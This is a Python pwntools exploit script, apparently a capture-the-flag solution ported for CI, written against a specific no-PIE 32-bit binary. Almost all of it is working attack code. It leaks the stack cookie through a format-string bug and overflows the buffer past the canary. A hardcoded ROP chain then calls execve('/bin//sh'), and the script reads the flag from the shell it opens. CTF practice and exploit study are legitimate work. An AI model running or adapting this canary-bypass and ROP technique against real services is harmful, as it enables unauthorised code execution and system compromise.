#!/usr/bin/env python3
# Python 3 port of solve.py for CI: leaks the stack cookie with a format
# string, then overflows into a static ROP chain (fixed gadgets, no-PIE
# binary). Target host/port come from argv; prints the flag instead of
# dropping to an interactive shell.
import struct
import sys

from pwn import context, log, remote

context.log_level = "info"

HOST = sys.argv[1] if len(sys.argv) > 1 else "localhost"
PORT = int(sys.argv[2]) if len(sys.argv) > 2 else 31337


def leak_cookie(r, offset):
    r.recvuntil(b"Welcome! What is your name? ")
    r.sendline(b"AAAA" + b"%%%d$08x" % offset + b"BBBB")
    r.recvuntil(b"Hello ")
    return r.recvuntil(b"BBBB")[4:-4]


# ROPgadget chain from the provided static binary (addresses are absolute).
rop = b"".join(struct.pack("<I", g) if isinstance(g, int) else g for g in [
    0x08070d6b, 0x080d7060, 0x0809504d, b"/bin", 0x08055bfb,  # .data = "/bin"
    0x08070d6b, 0x080d7064, 0x0809504d, b"//sh", 0x08055bfb,  # .data+4 = "//sh"
    0x08070d6b, 0x080d7068, 0x08055310, 0x08055bfb,           # .data+8 = 0
    0x080481d1, 0x080d7060,                                   # ebx = .data
    0x080cd681, 0x080d7068,                                   # ecx = .data+8
    0x08070d6b, 0x080d7068, 0x08055310,                       # edx = .data+8, eax = 0
    *([0x0807d4f6] * 11),                                     # eax = 11 (execve)
    0x0806e5ec,                                               # int 0x80
])

r = remote(HOST, PORT)
cookie = int(leak_cookie(r, 279), 16)
log.info("Cookie: %08x", cookie)
r.recvuntil(b"What can we help you with today? ")
r.sendline(b"A" * 1024 + struct.pack("<I", cookie) + b"B" * 12 + rop)

# execve("/bin/sh") succeeded: read the flag from the shell.
r.sendline(b"cat flag; echo DONE")
print(r.recvuntil(b"DONE", timeout=10).decode("latin-1"))
